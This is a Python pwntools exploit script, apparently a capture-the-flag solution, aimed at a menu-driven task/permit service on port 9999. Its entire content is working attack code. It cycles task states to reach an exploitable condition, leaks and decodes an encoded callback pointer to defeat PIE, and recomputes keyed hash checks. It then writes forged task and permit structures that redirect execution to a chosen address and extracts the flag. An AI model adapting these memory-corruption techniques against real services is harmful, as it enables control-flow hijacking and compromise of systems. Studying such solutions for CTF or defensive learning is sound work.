#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import re, sys, time
from pwn import *

context.log_level = 'info'
context.arch = 'amd64'

MASK = (1 << 64) - 1
K1 = 0x9e3779b185ebca87
C2545 = 0x2545f4914f6cdd1d
C517C = 0x517cc1b727220a95
C6A09 = 0x6a09e667f3bcc909
C94D = 0x94d049bb133111eb
C243F = 0x243f6a8885a308d3
CD1B = 0xd1b54a32d192ed03


def rol64(x, n):
    x &= MASK
    return ((x << n) | (x >> (64 - n))) & MASK


def F(a, b, c):
    x = a & MASK
    y = b & MASK
    acc = c & MASK
    for i in range(0x800):
        r = rol64((i ^ y) & MASK, (i % 29) + 1)
        t = (r + x) & MASK
        t ^= t >> 31
        x = (t * K1) & MASK
        u = (x + acc) & MASK
        u ^= y
        y = rol64(u, 17)
        acc = (acc + CD1B) & MASK
    return (x ^ y) & MASK


def enc(x):
    x &= MASK
    return (x ^ (x >> 17)) & MASK


def dec(y):
    y &= MASK
    return (y ^ (y >> 17) ^ (y >> 34) ^ (y >> 51)) & MASK


def recv_menu(p, timeout=6):
    return p.recvuntil(b'0 quit\n', timeout=timeout)


def submit(p, tid):
    p.sendline(b'1')
    p.recvuntil(b'id: ', timeout=5)
    p.sendline(str(tid).encode())
    return recv_menu(p)


def cancel(p, tid):
    p.sendline(b'2')
    p.recvuntil(b'id: ', timeout=5)
    p.sendline(str(tid).encode())
    return recv_menu(p)


def drain(p):
    p.sendline(b'3')
    return recv_menu(p)


def inspect_task(p, tid):
    p.sendline(b'4')
    p.recvuntil(b'id: ', timeout=5)
    p.sendline(str(tid).encode())
    return recv_menu(p)


def revise_task(p, tid, data):
    p.sendline(b'5')
    p.recvuntil(b'id: ', timeout=5)
    p.sendline(str(tid).encode())
    p.recvuntil(b'length: ', timeout=5)
    p.sendline(str(len(data)).encode())
    p.recvuntil(b'hex: ', timeout=5)
    p.sendline(data.hex().encode())
    return recv_menu(p)


def revise_permit(p, tid, data):
    p.sendline(b'6')
    p.recvuntil(b'id: ', timeout=5)
    p.sendline(str(tid).encode())
    p.recvuntil(b'length: ', timeout=5)
    p.sendline(str(len(data)).encode())
    p.recvuntil(b'hex: ', timeout=5)
    p.sendline(data.hex().encode())
    return recv_menu(p)


def audit_task(p, tid):
    p.sendline(b'8')
    p.recvuntil(b'id: ', timeout=5)
    p.sendline(str(tid).encode())
    return recv_menu(p)


def audit_permit(p, tid):
    p.sendline(b'9')
    p.recvuntil(b'id: ', timeout=5)
    p.sendline(str(tid).encode())
    return recv_menu(p)


def fire(p, timeout=8):
    p.sendline(b'7')
    return p.recvuntil(b'0 quit\n', timeout=timeout)


def exploit(p, tid=1):
    recv_menu(p)
    # 3 drain cycles: counter 0 -> 1 -> 2 -> 3, state ends at 3
    for _ in range(3):
        submit(p, tid)
        cancel(p, tid)
        drain(p)
    # final submit: worker gate sees state==3 and matching p/q -> state=4
    submit(p, tid)

    # leak PIE base from p->callback stored as enc(base+0x14de)
    r = inspect_task(p, tid)
    m = re.search(rb'callback=(0x[0-9a-fA-F]+)', r)
    if not m:
        raise RuntimeError('inspect leak failed: %r' % r)
    cb_enc = int(m.group(1), 16)
    cb = dec(cb_enc)
    base = cb - 0x14de
    log.info('callback enc=%#x dec=%#x base=%#x', cb_enc, cb, base)

    # leak q[0] (permit hash) for the final submit
    r = audit_permit(p, tid)
    m = re.search(rb'permit-stale=([0-9a-fA-F]{16})', r)
    if not m:
        raise RuntimeError('permit leak failed: %r' % r)
    q0_hash = int(m.group(1), 16)
    counter = 3
    log.info('q0_hash=%#x', q0_hash)

    # derive page numbers from the hash formula
    r15 = ((base + 0x9048) >> 12) & MASK
    S = (r15 ^ C6A09) & MASK
    q_page = (q0_hash ^ ((C6A09 * counter) & MASK) ^ r15 ^
              ((C94D * tid) & MASK) ^ C243F) & MASK
    p_page = q_page  # p and q are consecutive 0x30/0x40 chunks in one page
    log.info('r15=%#x S=%#x q_page=%#x p_page=%#x', r15, S, q_page, p_page)

    ticket = (((C2545 * counter) & MASK) ^ r15 ^ p_page ^
              ((K1 * tid) & MASK) ^ C517C) & MASK
    q0 = (((C6A09 * counter) & MASK) ^ r15 ^ q_page ^
          ((C94D * tid) & MASK) ^ C243F) & MASK
    q8 = (q0 ^ ((K1 * tid) & MASK) ^ CD1B) & MASK

    r14 = (((C517C * counter) & MASK) ^ (tid ^ r15) ^ p_page ^
           ((q_page << 7) & MASK)) & MASK
    F1 = F(r14, (p_page ^ S) & MASK, C243F)
    F2 = F((q_page ^ F1) & MASK, (r14 ^ F1) & MASK, 0x13198a2e03707344)
    F3 = F((p_page ^ F2) & MASK, (q_page ^ F1) & MASK, 0xa4093822299f31d0)
    F4 = F((F2 ^ F3) & MASK, (r14 ^ F1) & MASK, 0x082efa98ec4e6c89)
    target = (base + 0x1b0c) & MASK
    log.info('ticket=%#x q0=%#x q8=%#x F1=%#x target=%#x', ticket, q0, q8, F1, target)

    task_payload = b''.join(x.to_bytes(8, 'little') for x in
                            [F1, 0, ticket, enc(target)])
    permit_payload = b''.join(x.to_bytes(8, 'little') for x in
                              [q0, q8, F2, F3, F4, 0, enc((base + 0x145b) & MASK)])
    revise_task(p, tid, task_payload)
    revise_permit(p, tid, permit_payload)

    r = fire(p)
    log.info('fire response: %r', r)
    return r


def main():
    if len(sys.argv) < 2:
        print('usage: python3 exp.py xxx.xxx.xxx.xxx')
        return
    host = sys.argv[1]
    p = remote(host, 9999, ssl=True, timeout=6)
    try:
        out = exploit(p)
    finally:
        try:
            p.close()
        except Exception:
            pass
    m = re.search(rb'flag\{[^}\r\n]+\}', out)
    if m:
        print('FLAG:', m.group(0).decode())
    else:
        print('NO FLAG IN OUTPUT')


if __name__ == '__main__':
    main()
